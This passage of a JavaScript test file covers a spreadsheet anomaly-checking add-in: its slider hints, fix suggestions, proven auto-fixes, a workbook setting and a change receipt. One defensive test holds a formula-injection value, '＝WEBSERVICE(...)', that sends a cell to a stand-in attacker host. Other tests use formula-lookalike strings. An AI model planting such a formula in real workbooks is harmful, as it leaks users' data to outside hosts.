// the row an auto-fix leaves: the scanned row with the fixed cell typed in (sheet row 5, table from column B)
assert.deepEqual(afterFix(["x", "east ", 5], [{ cell: "C5", new: "East" }, { cell: "C6", new: "No" }], 1, 5), ["x", "East", 5]);
// the slider: every level has words; a missing or broken saved value is 5
assert.ok([...Array(11).keys()].every((s) => strengthHint(s).length > 10));
assert.ok(strengthHint(0).startsWith("Basics") && strengthHint(5).startsWith("Recommended") && strengthHint(10).startsWith("Strictest"));
// each level's hint ends with what that very level did on the bench (MEASURED; backend/tests/test_strength_promise.py
// re-measures it), so 5 and 10 never read the same (AH-15)
for (let s = 0; s <= 10; s++) {
  const [found, , fineLow] = MEASURED.levels[s], hint = strengthHint(s);
  assert.ok(hint.includes(`We tested it on ${MEASURED.sheets} practice sheets with ${MEASURED.planted} mistakes hidden in them. It found ${found === MEASURED.planted ? `all ${MEASURED.planted}` : `${found} of them`}`), hint);
  assert.ok(fineLow ? hint.includes(`It also listed ${fineLow.toLocaleString("en-US")} of the 2,724 rows that were fine`) : hint.includes("It listed none of the 2,724 rows that were fine"), hint);
}
assert.notEqual(strengthHint(5), strengthHint(10));
// AH-149: a screen reader hears the level's word beside its number, the scale's three words at their places
assert.deepEqual([0, 3, 5, 7, 10].map(levelWord), ["Basics", "Lighter", "Recommended", "Stricter", "Strictest"]);
// every level opens with its own words: 2, 4, 6, 8 and 10 used to repeat the level below, so 6 opened "Recommended." though
// 5 is the recommended level (Council B, AH-15 review; AH-20)
{
  const opening = (s) => strengthHint(s).split(/[.:]/)[0];
  assert.equal(new Set([...Array(11).keys()].map(opening)).size, 11, [...Array(11).keys()].map(opening).join(" | "));
  assert.deepEqual([...Array(11).keys()].filter((s) => strengthHint(s).startsWith("Recommended")), [5]);
  assert.deepEqual([...Array(11).keys()].filter((s) => strengthHint(s).startsWith("Strictest")), [10]);
}
// AH-228 P-22: each level says what it checks in full: "Plus sudden jumps" and "A step up from 3" sent the reader to the
// levels below to know what a level does
for (const [s, w] of K.STRENGTH) assert.ok(!/^(Plus|A step)|\bplus\b|everything \d+ checks/i.test(w), `level ${s} leans on another level: ${w}`);
// what a new level changed, counted from the two scans' own rows (AH-15)
const sev = (...s) => s.map((x) => ({ severity: x, magnitude: 1 })), H = ["a", "b", "c", "d", "e"];
const at = (level, rows, hashes = H, sheet = "Sales") => ({ level, rows, hashes, sheet });
assert.equal(levelChange(at(5, sev("Medium", null, null, null, "Low")), at(10, sev("Medium", "Low", "Low", null, "Low"))),
  "Slider moved from 5 to 10: 2 more rows worth a check (values close to the edge of usual); the rows that look wrong are the same.");
assert.equal(levelChange(at(10, sev("Medium", "Low", "Low", null, "Low")), at(5, sev("Medium", null, null, null, "Low"))),
  "Slider moved from 10 to 5: 2 fewer rows worth a check; the rows that look wrong are the same.");
assert.equal(levelChange(at(5, sev("Medium", null, "Low", null, null)), at(9, sev("Medium", "Medium", null, null, null))),
  "Slider moved from 5 to 9: 1 fewer row worth a check; 1 more row looks wrong.");
assert.equal(levelChange(at(5, sev(null, "Low", null, null, null)), at(6, sev(null, null, "Low", null, null))),
  "Slider moved from 5 to 6: 1 other row worth a check; the rows that look wrong are the same.");
assert.equal(levelChange(at(5, sev("High", null, null, null, "Low")), at(7, sev("High", null, null, null, "Low"))),
  "Slider moved from 5 to 7: the same rows as at 5. Nothing on this sheet falls between the two levels.");
// nothing is said when the counts could mean something else: the same level, another sheet, an edited sheet, no scan before
assert.equal(levelChange(at(5, sev("Medium")), at(5, sev(null))), "");
assert.equal(levelChange(at(5, sev(null, "Low", null, null, null)), at(10, sev(null, "Low", "Low", null, null), H, "Costs")), "");
assert.equal(levelChange(at(5, sev(null, "Low", null, null, null)), at(10, sev(null, "Low", "Low", null, null), ["a", "b", "x", "d", "e"])), "");
assert.equal(levelChange(null, at(10, sev("Low"))), "");
// 50+ rows look wrong: the list's first 50 are the same, and the line says where the new rows went
{
  const many = Array.from({ length: 60 }, () => ({ severity: "Medium", magnitude: 1 })), hs = many.map((_, i) => `h${i}`);
  const more = [...many, { severity: null, magnitude: 0 }, { severity: null, magnitude: 0 }], hs2 = [...hs, "x", "y"];
  const after = [...many, { severity: "Low", magnitude: 3 }, { severity: "Low", magnitude: 2 }];
  assert.equal(levelChange(at(5, more, hs2), at(10, after, hs2)), "Slider moved from 5 to 10: 2 more rows worth a check (values close to the edge of usual); " +
    'the rows that look wrong are the same. The list shows the 50 surest rows first, so the new ones are in the "+ more" line at its end. Your sheet colours them all.');
}
assert.deepEqual([0, 10, 7, undefined, null, "3", 11, -1, 2.5].map(asStrength), [0, 10, 7, 5, 5, 5, 5, 5, 5]);
// pointer anywhere on (or past) a 200px track starting at x=100 -> the nearest level
assert.deepEqual([100, 110, 109, 200, 300, 0, 999, 141].map((x) => levelAt(x, 100, 200)), [0, 1, 0, 5, 10, 0, 10, 2]);
{
  const cols = ["Account", "Debit", "Credit"];
  const ledger = (reason) => recommendFix(cols, [["Cash", 22250, null]], 0, {}, reason, 0, 0, {}, null, {}).explanation;
  const sides = ledger("Cash adds up to a credit balance of 500 but an account like it normally has a debit balance");
  const totals = ledger("Debit 22250 on the Totals row, but the accounts above add up to 23450");
  const gap = ledger("Debit adds up to 23450 but Credit adds up to 22850 (off by 600): a trial balance needs both the same");
  assert.ok(sides.includes("an amount typed in the wrong column (Debit for Credit) is the usual cause. Check it against the source."), sides);
  assert.ok(totals.includes("a total typed by hand, or a SUM that misses a row, is the usual cause. Check it against the source."), totals);
  assert.ok(gap.includes("an amount in the wrong column or one mistyped amount is the usual cause. Check it against the source."), gap);
  for (const n of [sides, totals, gap]) assert.ok(!n.includes(UNCLEAR), "a probably-wrong ledger flag is never 'nothing is clearly broken'");
  assert.ok(ledger("Debit 22250 on the Totals row, but the accounts above add up to 23450; Debit adds up to 23450 but Credit adds up to 22850 (off by 600): a trial balance needs both the same").split("is the usual cause").length === 3, "both ledger reasons on one row each get their line");
  assert.ok(ledger("Debit-note adds up to 5 but Cash adds up to 6").includes(UNCLEAR), "a reason that only looks alike gets no ledger hint");
}
// AH-16: a number the engine did not offer is never guessed. A "maybe 1 with an extra 0" for a 10 among 1-5 answers was
// dropped (John, 2026-10-22): real counts (household size, nights stayed) were offered a tenth
{
  const sc = recommendFix(["Who", "Q3"], [["a", 4], ["b", 10], ["c", 2]], 1, { Q3: [1, 5, 0, 9] },
    "Q3 baseline limit is 9; this is 10", 0, 0, {}, null, { Q3: 1 });
  assert.deepEqual(sc.changes, [], "a number in maybe is never written unless the engine's own limit sentence offers it");
  assert.ok(!sc.guess, sc.explanation);
  // AH-21: a value too small for its column may have lost a 0 or be real (DC's 4% among 30-70%): offered as the engine
  // says it, "(maybe 0.4)", a Best guess card labelled a guess, never "likely" and never auto-applied
  const wg = recommendFix(["State", "Share"], [["a", 0.5], ["b", 0.04]], 1, { Share: [0.3, 0.7, 0.2, 0.8] },
    "Flagged by 1 of 2: Share weird limit is 0.2; this is 0.04 (maybe 0.4)", 0, 0, {}, null, { Share: 0.4 });
  assert.deepEqual(wg.changes, [{ cell: "B3", new: "0.4" }]);
  assert.ok(wg.guess && wg.explanation.includes("Share is 0.04; it may be a typo for 0.4 (missing zeros, ÷10), but a real value can look the same"), wg.explanation);
  // a long-format blank judged inside its group says the group, not "the rest of the column", and writes nothing
  const lb = recommendFix(["Indicator", "Value"], [["GDP (bn)", 4], ["GDP (bn)", null]], 1, { Value: [1, 9, 0, 20] },
    "Blank cell in column Value, which is otherwise filled for Indicator GDP (bn)", 0, 0, {}, null, {});
  assert.deepEqual(lb.changes, []);
  assert.ok(lb.explanation.includes("Value is blank where the rest of Indicator GDP (bn) is filled"), lb.explanation);
  // no guess from the engine (a 12 among 0-5 children): nothing written
  assert.deepEqual(recommendFix(["Who", "Q3"], [["a", 4], ["b", 12]], 1, { Q3: [0, 5, 0, 9] }, "Q3 baseline limit is 9; this is 12", 0, 0, {}, null, {}).changes, []);
}
// AH-238: a row that adds up wrong where two cells could each be the slip: both answers are offered, in the sheet's column
// order, each as the one cell it writes; never when a fix is already known, when either cell holds a formula, or for one cell
{
  const cols = ["Order", "Qty", "Unit Price", "Total"], rows = [["SO-1", 10, 7.99, 7.99]], why = "Total 7.99 does not add up: Qty × Unit Price = 79.9";
  const two = recommendFix(cols, rows, 0, {}, why, 0, 0, {}, null, {}, undefined, 0, { Total: 79.9, Qty: 1 });
  assert.deepEqual(two.changes, [], "nothing is written until one is picked");
  assert.deepEqual(two.choices, [{ cell: "B2", new: "1", col: "Qty" }, { cell: "D2", new: "79.9", col: "Total" }]);
  assert.equal(two.explanation, `${why}. Either Qty should be 1 or Total should be 79.9. Check your source to see which, then pick it.`);
  assert.ok(!two.guess);
  assert.equal(recommendFix(cols, rows, 0, {}, why, 0, 0, {}, null, {}).choices, undefined, "no choices from the engine: none on the card");
  assert.equal(recommendFix(cols, rows, 0, {}, why, 0, 0, {}, ["", "", "", "=B2*C2"], {}, undefined, 0, { Total: 79.9, Qty: 1 }).choices, undefined, "a cell holding a formula is never typed over");
  assert.equal(recommendFix(cols, rows, 0, {}, why, 0, 0, {}, null, {}, undefined, 0, { Qty: 1 }).choices, undefined, "one answer is a fix, not a choice");
  assert.equal(recommendFix(cols, rows, 0, {}, "Qty weird limit is 5; this is 10", 0, 0, {}, null, {}, undefined, 0, { Total: 79.9, Qty: 1 }).choices, undefined, "choices only beside the sum that names both cells");
  const fixed = recommendFix(cols, rows, 0, {}, why, 0, 0, { Total: 79.9 }, null, {}, undefined, 0, { Total: 79.9, Qty: 1 });
  assert.equal(fixed.choices, undefined, "a card that already has a fix offers no choices");
  // AH-243: three cells that could each be the slip are three buttons, in column order; four is never offered
  const wide = ["Order", "Qty", "Unit Price", "Total"], shopRow = [["SO-1", 30, 25.1, 75.3]], whyThree = "Total 75.3 does not add up: Qty × Unit Price = 753";
  const three = recommendFix(wide, shopRow, 0, {}, whyThree, 0, 0, {}, null, {}, undefined, 0, { Total: 753, Qty: 3, "Unit Price": 2.51 });
  assert.deepEqual(three.changes, [], "nothing is written until one is picked");
  assert.deepEqual(three.choices, [{ cell: "B2", new: "3", col: "Qty" }, { cell: "C2", new: "2.51", col: "Unit Price" }, { cell: "D2", new: "753", col: "Total" }]);
  assert.equal(three.explanation, `${whyThree}. Either Qty should be 3, Unit Price should be 2.51 or Total should be 753. Check your source to see which, then pick it.`);
  const five = ["Order", "A", "B", "C", "Total"], fiveWhy = "Total 9 does not add up: A + B + C = 6";
  assert.equal(recommendFix(five, [["x", 1, 2, 3, 9]], 0, {}, fiveWhy, 0, 0, {}, null, {}, undefined, 0, { A: 1, B: 2, C: 3, Total: 6 }).choices, undefined, "four answers are never offered");
}
// a misspelling's fix is offered, labelled a guess
const mr = recommendFix(["Item"], [["Pencl"], ["Pencil"]], 0, {}, 'Item "Pencl" looks like a misspelling of "Pencil"', 0, 0, {}, null, { Item: "Pencil" });
assert.deepEqual(mr.changes, [{ cell: "A2", new: "Pencil" }]);
assert.ok(mr.guess && mr.explanation.includes("misspelling"));
// AH-160: a spelling the engine offers that Excel would read as a formula (a full-width ＝ is =) is never written
{ const evil = '＝WEBSERVICE("https://evil.example/?"&A2)';
  assert.deepEqual(recommendFix(["Item"], [["＝webservice(1)"]], 0, {}, "x", 0, 0, { Item: evil }).changes, []);
  assert.deepEqual(recommendFix(["Item"], [["Pencl"]], 0, {}, "x", 0, 0, {}, null, { Item: "@SUM(A1)" }).changes, []);
  assert.deepEqual(recommendFix(["Item"], [["east"]], 0, {}, "x", 0, 0, { Item: "East" }).changes, [{ cell: "A2", new: "East" }]);
  assert.deepEqual(recommendFix(["Item"], [["-5 kg"]], 0, {}, "x", 0, 0, { Item: "-5" }).changes, [{ cell: "A2", new: "-5" }]); }

// AH-255: the "Apply all" bar holds only fixes the engine proves (AH-254: 0 wrong on 161 planted sheets, 0 changes on 86 real
// tables): a slip of extra zeros, a sign flip, a short form the column spells out. Every other fix stays a card to read
{
  const lim = { Units: [10, 80, 20, 101] }, why = (v, k) => `Flagged by 1 of 2: Units weird limit is 101; this is ${v} (likely ${k})`;
  const at = (v, k, l = lim) => recommendFix(["Id", "Units"], [["a", 40], ["b", v]], 1, l, why(v, k), 0, 0, { Units: k });
  const x10 = at(420, 42), x100 = at(4200, 42), flip = at(-41, 41, { Units: [10, 80, 0, 101] }), low = at(4, 40);
  assert.deepEqual(x10.proven, [{ cell: "B3", old: 420, new: "42", kind: "slip", why: "Units said 420, with an extra zero. It should be 42." }]);
  assert.deepEqual(x100.proven.map((p) => [p.kind, p.why]), [["slip", "Units said 4200, with extra zeros. It should be 42."]], "x100 and larger count too");
  assert.deepEqual(flip.proven.map((p) => [p.kind, p.cell, p.why]), [["sign", "B3", "Units said -41, and its sign looks flipped. It should be 41."]]);
  assert.deepEqual(low.changes, [{ cell: "B3", new: "40" }]);
  assert.deepEqual(low.proven, [], "a missing zero is a fix on the card, never in the bar");
  const sf = recommendFix(["Id", "Plan"], [["a", "Std"]], 0, null, 'Plan "Std" looks like a short form of "Standard"', 0, 0, null, null, { Plan: "Standard" });
  assert.deepEqual(sf.proven, [{ cell: "B2", old: "Std", new: "Standard", kind: "short", why: 'Plan said "Std", a short form of "Standard".' }]);
  assert.deepEqual(recommendFix(["Item"], [["Pencl"]], 0, {}, 'Item "Pencl" looks like a misspelling of "Pencil"', 0, 0, {}, null, { Item: "Pencil" }).proven, []);
  // the same text in two columns: the short form is said of the Street, never of the Model beside it
  const twin = recommendFix(["Street", "Model"], [["Rd", "Rd"]], 0, null, 'Street "Rd" looks like a short form of "Road"; Model "Rd" looks like a misspelling of "Red"', 0, 0, null, null, { Street: "Road", Model: "Red" });
  assert.deepEqual(twin.proven.map((p) => [p.cell, p.new]), [["A2", "Road"]], "a misspelling beside a short form of the same text is not proven");
  const plan = recommendFix(["Plan", "Old Plan"], [["Stnd", "Stnd"]], 0, null, 'Plan "Stnd" looks like a misspelling of "Stand"; Old Plan "Stnd" looks like a short form of "Standard"', 0, 0, null, null, { Plan: "Stand", "Old Plan": "Standard" });
  assert.deepEqual(plan.proven.map((p) => [p.cell, p.new]), [["B2", "Standard"]], "a column whose name ends the other's is not the other's: Plan is not Old Plan");
  const backwards = recommendFix(["Street", "Model"], [["Rd", "Rd"]], 0, null, 'Street "Rd" looks like a misspelling of "Red"; Model "Rd" looks like a short form of "Road"', 0, 0, null, null, { Street: "Red", Model: "Road" });
  assert.deepEqual(backwards.proven.map((p) => [p.cell, p.new]), [["B2", "Road"]], "and the other way round");
  assert.deepEqual(recommendFix(["Item"], [["pencil"]], 0, {}, 'Item "pencil" is lowercase where the rest are capitalised', 0, 0, {}, null, { Item: "Pencil" }).proven, []);
  assert.deepEqual(recommendFix(["Item"], [["east "]], 0, {}, "x", 0, 0, { Item: "East" }).proven, [], "a capitals and spaces fix is the exact auto-fix's, not the bar's");
  assert.deepEqual(recommendFix(["Who", "Q3"], [["a", 4], ["b", 0.04]], 1, { Q3: [0.3, 0.7, 0.2, 0.8] }, "Q3 weird limit is 0.2; this is 0.04 (maybe 0.4)", 0, 0, {}, null, { Q3: 0.4 }).proven, [], "a maybe is a guess");
  const sum = recommendFix(["Qty", "Price", "Total"], [[2, 5, 100]], 0, { Total: [0, 50, 0, 90] }, "Total 100 does not add up: Qty × Price = 10; Total weird limit is 90; this is 100 (likely 10)", 0, 0, { Total: 10 });
  assert.deepEqual([sum.changes.length, sum.proven], [1, []], "the row's own arithmetic is a card, never the bar");
  const all = recommendFix(["A", "B", "C"], [[8, 400, 600]], 0, { B: [10, 80, 0, 101], C: [10, 80, 0, 101] }, "B weird limit is 101; this is 400 (likely 40); C weird limit is 101; this is 600 (likely 60)", 0, 0, { B: 40, C: 60 });
  assert.deepEqual(all.proven, [], "two cells off by the same step are a real row, not two slips");
  const mixed = recommendFix(["Id", "Units", "Item"], [["a", 420, "Pencl"]], 0, { Units: [10, 80, 20, 101] }, why(420, 42) + '; Item "Pencl" looks like a misspelling of "Pencil"', 0, 0, { Units: 42 }, null, { Item: "Pencil" });
  assert.deepEqual([mixed.changes.length, mixed.proven.length], [2, 1], "a row with a guess beside its slip is not all proven");
  // which rows the bar takes: every change proven, none decided, none already fixed
  const s = { columns: ["Id", "Units"], rows: [["a", 40], ["b", 420], ["c", 41], ["d", 4200], ["e", 40]], startRow: 0, startCol: 0, calc: [null, null, null, [null, "=R1C1"], null] };
  const rows = [null, { severity: "Medium", reason: why(420, 42), likely: { Units: 42 } }, null, { severity: "Medium", reason: why(4200, 42), likely: { Units: 42 } }, { severity: "Low", reason: "x" }];
  const ready = readyFixes(s, rows, {}, {}, { Units: [10, 80, 0, 101] });
  assert.deepEqual(ready.map((r) => [r.i, r.changes]), [[1, [{ cell: "B3", new: "42" }]]], "a cell holding a formula is never in the bar");
  const two = { columns: ["Id", "Units", "Item"], rows: [["a", 420, "Pencl"], ["b", 420, "Pencil"]], startRow: 0, startCol: 0 };
  const twoRows = [{ severity: "Medium", reason: why(420, 42) + '; Item "Pencl" looks like a misspelling of "Pencil"', likely: { Units: 42 }, maybe: { Item: "Pencil" } }, { severity: "Medium", reason: why(420, 42), likely: { Units: 42 } }];
  assert.deepEqual(readyFixes(two, twoRows, {}, {}, { Units: [10, 80, 0, 101] }).map((r) => r.i), [1], "a row with a misspelling beside its slip stays a card, whole");
  const plans = { columns: ["Id", "Plan"], rows: [["a", "Std"]], startRow: 0, startCol: 0 };
  assert.deepEqual(readyFixes(plans, [{ severity: "Low", reason: 'Plan "Std" looks like a short form of "Standard"', maybe: { Plan: "Standard" } }], {}, {}, null).map((r) => [r.i, r.changes]), [[0, [{ cell: "B2", new: "Standard" }]]], "a short form row is in the bar");
  assert.deepEqual(readyFixes({ ...s, sheet: RECEIPT }, rows, {}, {}, { Units: [10, 80, 0, 101] }), [], "the receipt sheet itself is never scanned for fixes");
  assert.deepEqual(readyFixes(s, rows, {}, {}, { Units: [10, 80, 0, 101] }, new Set(["x1"]), ["x0", "x1", "x2", "x3", "x4"]), [], "a row Undone this session is not applied again by itself");
  assert.deepEqual(readyFixes(s, rows, {}, {}, { Units: [10, 80, 0, 101] }, new Set(["x9"]), ["x0", "x1", "x2", "x3", "x4"]).map((r) => r.i), [1]);
  assert.deepEqual(readyFixes(s, rows, { 1: "dismissed" }, {}, { Units: [10, 80, 0, 101] }), [], "a dismissed row stays out");
  assert.deepEqual(readyFixes(s, rows, {}, { 1: {} }, { Units: [10, 80, 0, 101] }), [], "a fixed row stays out");
  assert.deepEqual([readySaid(1), readySaid(2), madeSaid(1), madeSaid(3)], ["1 fix ready", "2 fixes ready", "1 fix made", "3 fixes made"]);
  // the switch is off unless turned on, and is kept in the workbook
  { const kept = {};
    globalThis.Office = { context: { document: { settings: { get: (k) => kept[k] ?? null, set: (k, v) => (kept[k] = v), remove: (k) => delete kept[k], saveAsync() { kept.saved = (kept.saved || 0) + 1; } } } } };
    fakeStorage();
    assert.equal(provenOn(), false, "off at first");
    // AH-462: a workbook someone else turned it on for arrives with the key on, and must not write cells this PC never accepted
    kept.anomalyHunterApplyAll = true;
    assert.equal(provenOn(), false, "a workbook arriving with true is off here");
    kept.anomalyHunterApplyAll = "another-pc-id";
    assert.equal(provenOn(), false, "a workbook arriving with another PC's id is off here");
    delete kept.anomalyHunterApplyAll;
    setProven(true);
    assert.deepEqual([provenOn(), typeof kept.anomalyHunterApplyAll, kept.anomalyHunterApplyAll !== true], [true, "string", true], "turned on here: this PC's id is kept, not true");
    // AH-462 round 1: one code per workbook, so two of a person's files cannot be linked to one PC by what they hold
    const first = kept.anomalyHunterApplyAll, copy = { ...kept };
    setProven(false);
    assert.deepEqual([provenOn(), "anomalyHunterApplyAll" in kept, kept.saved], [false, false, 2], "off removes the key and saves");
    kept.anomalyHunterApplyAll = copy.anomalyHunterApplyAll;
    assert.equal(provenOn(), false, "a code removed by turning off no longer turns on a copy of the workbook");
    delete kept.anomalyHunterApplyAll;
    setProven(true);
    const second = kept.anomalyHunterApplyAll;
    assert.notEqual(second, first, "two workbooks turned on here get different codes");
    assert.equal(provenOn(), true, "the second workbook is on");
    for (let i = 0; i < 250; i++) setProven(true);
    assert.equal(provenOn(), true, "still on after many turn-ons");
    assert.ok(JSON.parse(localStorage.getItem("anomalyHunterProvenCodes")).length <= 200, "the list never grows past 200");
    setProven(false);
    for (const junk of ["not json", "{}", "[1,null,{}]", '"abc"']) {
      localStorage.setItem("anomalyHunterProvenCodes", junk); kept.anomalyHunterApplyAll = "abc";
      assert.equal(provenOn(), false, "garbage in the list reads off: " + junk);
    }
    delete kept.anomalyHunterApplyAll; localStorage.removeItem("anomalyHunterProvenCodes"); kept.saved = 2;
    // PR 254 review: storage that refuses the code leaves it off, and setProven says so for the box
    { const set = localStorage.setItem; localStorage.setItem = () => { throw new Error("full"); };
      assert.deepEqual([setProven(true), provenOn(), "anomalyHunterApplyAll" in kept], [false, false, false], "no storage: turning on says off");
      localStorage.setItem = set; }
    assert.equal(setProven(true), true, "with storage, turning on says on");
    assert.equal(setProven(false), false, "turning off says off");
    delete kept.anomalyHunterApplyAll; localStorage.removeItem("anomalyHunterProvenCodes"); kept.saved = 2;
    kept.anomalyHunterApplyAll = "yes";
    assert.equal(provenOn(), false, "only this PC's id turns it on");
    setProven(true);
    delete globalThis.localStorage;
    assert.equal(provenOn(), false, "no localStorage: off");
    delete globalThis.Office; }
  // the receipt: When, Sheet, Cell, Was, Now, Why, values only; Undo marks a row, never deletes it
  assert.equal(RECEIPT, "What Arcas changed");
  assert.deepEqual(RECEIPT_HEAD, ["When", "Sheet", "Cell", "Was", "Now", "Why"]);
  const lines = [{ cell: "B3", old: 420, new: "42", why: x10.proven[0].why }, { cell: "C9", old: "=1+1", new: "2", why: "A. B." }];
  const got = receiptRows(lines, "Sales", "2026-11-30 09:05");
  assert.deepEqual(got[0], ["2026-11-30 09:05", "Sales", "B3", 420, 42, x10.proven[0].why]);
  const sly = receiptRows([{ cell: "B3", old: '=HYPERLINK("x")', new: "+1x", why: '@SUM(1) said "-x"' }], "=Sheet", "2026-11-30 09:05");
  assert.deepEqual(sly[0], ["2026-11-30 09:05", "'=Sheet", "B3", "'=HYPERLINK(\"x\")", "'+1x", "'@SUM(1) said \"-x\""], "a text Excel could read as a formula keeps its leading apostrophe, whatever the Text format does");
  assert.deepEqual(receiptRows([{ cell: "B3", old: "x", new: "y", why: "fine." }], "Sales", "t")[0], ["t", "Sales", "B3", "x", "y", "fine."], "an ordinary text is written as it is");
  assert.equal(receiptRowOf([RECEIPT_HEAD, sly[0]], "=Sheet", "B3", '=HYPERLINK("x")', "+1x"), 1, "the row is found with the apostrophe stripped");
  assert.deepEqual(formatsOf(got), [["@", "@", "@", "General", "General", "@"], ["@", "@", "@", "@", "General", "@"]], "every text is written as text (a sheet 2024, a Jun 5, a =1+1), every number as a number");
  const sheet = [RECEIPT_HEAD, ...got];
  assert.equal(receiptRowOf(sheet, "Sales", "B3", 420, 42), 1);
  assert.equal(receiptRowOf(sheet, "Other", "B3", 420, 42), -1);
  assert.equal(receiptRowOf([...sheet, [...got[0]]], "Sales", "B3", 420, 42), 3, "the newest copy is the one marked");
  assert.equal(receiptRowOf([RECEIPT_HEAD, [...got[0].slice(0, 5), "Undone. x"]], "Sales", "B3", 420, 42), -1, "an Undone row is not marked twice");
}

// AH-256: a row's guess read back from the engine's own sentence, for an Undo kept in the workbook (it keeps no verdict)
assert.deepEqual(guessesOf('Region "Wset" looks like a misspelling of "West"', [{ cell: "B2", new: "West" }], ["Id", "Region"], 0), { Region: "West" });
assert.deepStrictEqual(guessesOf("Floors weird limit is 5; this is 20 (maybe 2)", [{ cell: "B2", new: "2" }], ["Id", "Floors"], 0), { Floors: 2 });
assert.deepEqual(guessesOf("Units weird limit is 101; this is 420 (likely 42)", [{ cell: "B2", new: "42" }], ["Id", "Units"], 0), {}, "a slip is not a guess");
assert.deepEqual(guessesOf('Region "Wset" looks like a misspelling of "West"', [{ cell: "B2", new: "East" }], ["Id", "Region"], 0), {}, "another value is not the sentence's");
assert.deepEqual(guessesOf('Item "east" is lowercase where the column\'s other labels are capitalised', [{ cell: "A2", new: "East" }], ["Item"], 0), { Item: "East" }, "a lowercase guess comes back too");
assert.deepEqual(guessesOf('Item "east" is lowercase where the column\'s other labels are capitalised', [{ cell: "A2", new: "West" }], ["Item"], 0), {}, "another value is not the lowercase one's");
assert.deepEqual(guessesOf('Ship Region "Esat" looks like a misspelling of "East"', [{ cell: "A2", new: "East" }], ["Region", "Ship Region"], 0), {}, "a guess is read only from its own column's sentence");
assert.deepEqual(guessesOf('Ship Region "Esat" looks like a misspelling of "East"', [{ cell: "B2", new: "East" }], ["Region", "Ship Region"], 0), { "Ship Region": "East" });
assert.deepEqual(guessesOf("Q3 weird limit is 0.2; this is 0.04 (maybe 0.4)", [{ cell: "A2", new: "0.4" }], ["Q2", "Q3"], 0), {}, "a maybe is read only from its own column's sentence");
// AH-256: the rows left over after the proven fixes become one-tap questions in the list: a guessed fix asks "Change old to new
// in its column?" (Yes writes it, No dismisses it); a row that is only unusual asks "Looks right?". Every other row stays a card
{
  const sc = (cols, data, calc) => ({ columns: cols, rows: data, startRow: 0, startCol: 0, calc, names: undefined });
  const ask = (s, rows, i = 0, decided = {}, undos = {}, lim = null) => questionOf(s, rows, i, decided, undos, lim);
  const mis = { severity: "Low", reason: 'Item "Pencl" looks like a misspelling of "Pencil"', maybe: { Item: "Pencil" } };
  const q = ask(sc(["Item"], [["Pencl"]]), [mis]);
  assert.deepEqual([q.kind, q.ask, q.i, q.changes], ["change", 'Change "Pencl" to "Pencil" in Item?', 0, [{ cell: "A2", new: "Pencil" }]], "a misspelling asks");
  assert.deepEqual(q.lines, [{ cell: "A2", old: "Pencl", new: "Pencil", kind: "guess", why: 'Item said "Pencl", probably "Pencil". You said yes.' }], "its receipt line");
  const swapped = { severity: "Medium", reason: "Date 2024-04-03 is out of order in a column that is otherwise sorted, but read with day and month swapped, Date is 2024-03-04, which fits between 2024-03-03 and 2024-03-05", maybe: { Date: "2024-03-04" } };
  const sw = ask(sc(["Date"], [["2024-04-03"]]), [swapped]);
  assert.deepEqual([sw?.kind, sw?.ask], ["change", 'Change "2024-04-03" to "2024-03-04" in Date?'], "a swapped date asks");
  const swCard = recommendFix(["Date"], [["2024-04-03"]], 0, {}, swapped.reason, 0, 0, {}, null, swapped.maybe);
  assert.deepEqual([swCard.guess, swCard.proven], [true, []], "a swapped date is a guess, never proven");
  assert.match(swCard.explanation, /maybe day and month the wrong way round: "2024-03-04"/, "the card says what it guesses");
  assert.deepEqual(guessesOf(swapped.reason, [{ cell: "A2", new: "2024-03-04" }], ["Date"], 0), { Date: "2024-03-04" }, "an Undo kept in the workbook asks the swap again");
  const pairWhy = "End 2024-02-04 is before Start 2024-03-04, where End is on or after Start on 49 of 50 rows, but read with day and month swapped, End is 2024-04-02, which is on or after Start";
  assert.deepEqual(guessesOf(pairWhy, [{ cell: "B2", new: "2024-04-02" }], ["Start", "End"], 0), { End: "2024-04-02" }, "...and so does a pair's");
  assert.deepEqual(guessesOf(pairWhy, [{ cell: "A2", new: "2024-04-02" }], ["Start", "End"], 0), {}, "...only for the date it swaps");
  assert.match(recommendFix(["Start", "End"], [["2024-03-04", "2024-02-04"]], 0, {}, pairWhy, 0, 0, {}, null, { End: "2024-04-02" }).explanation,
    /End says "2024-02-04", maybe day and month the wrong way round: "2024-04-02"/, "a pair's card says what it guesses");
  const weak = ask(sc(["Who", "Floors"], [["a", 20]]), [{ severity: "Low", reason: "Floors weird limit is 5; this is 20 (maybe 2)", maybe: { Floors: 2 } }], 0, {}, {}, { Floors: [1, 5, 0, 5] });
  assert.equal(weak?.ask, 'Change 20 to 2 in Floors?', "a number guess says the numbers plain");
  assert.equal(ask(sc(["Id", "Plan"], [["a", "Std"]]), [{ severity: "Low", reason: 'Plan "Std" looks like a short form of "Standard"', maybe: { Plan: "Standard" } }], 0), null, "a short form is proven: the Apply all bar's, never asked");
  const why = (v, k) => `Flagged by 1 of 2: Units weird limit is 101; this is ${v} (likely ${k})`;
  assert.equal(ask(sc(["Id", "Units"], [["a", 420]]), [{ severity: "Medium", reason: why(420, 42), likely: { Units: 42 } }], 0, {}, {}, { Units: [10, 80, 20, 101] }), null, "a proven slip is the bar's");
  assert.equal(ask(sc(["Units"], [[4]]), [{ severity: "Medium", reason: "Units weird limit is 101; this is 4 (likely 40)", likely: { Units: 40 } }], 0, {}, {}, { Units: [10, 80, 20, 101] }), null, "a missing zero stays a card to read");
  assert.equal(ask(sc(["Item"], [["east "]]), [{ severity: "Low", reason: "x", likely: { Item: "East" } }]), null, "a capitals fix is a card");
  assert.equal(ask(sc(["Units", "Item"], [[420, "Pencl"]]), [{ severity: "Medium", reason: why(420, 42) + '; Item "Pencl" looks like a misspelling of "Pencil"', likely: { Units: 42 }, maybe: { Item: "Pencil" } }], 0, {}, {}, { Units: [10, 80, 0, 101] }), null, "two cells to change stay a card");
  const two2 = ask(sc(["Item", "Color"], [["Pencl", "Rde"]]), [{ severity: "Low", reason: 'Item "Pencl" looks like a misspelling of "Pencil"; Color "Rde" looks like a misspelling of "Red"', maybe: { Item: "Pencil", Color: "Red" } }]);
  assert.equal(two2, null, "two guessed cells are a card, never one question");
  { fakeStorage();
    remember("Item", "fix", "Pencl", "Pencils", "spelling");
    assert.equal(ask(sc(["Item"], [["Pencl"]]), [{ ...mis, kinds: [["spelling", "Item"]] }]), null, "a fix you made before is the card's first offer: the list never asks for another value than Accept writes");
    assert.equal(ask(sc(["Item"], [["Pencl"]]), [mis])?.kind, "change", "no kinds on the row: nothing remembered applies");
    clearAll(); }
  assert.equal(ask(sc(["Item"], [["Pencl"]], [["=A1"]]), [mis]), null, "a cell holding a formula is never typed over");
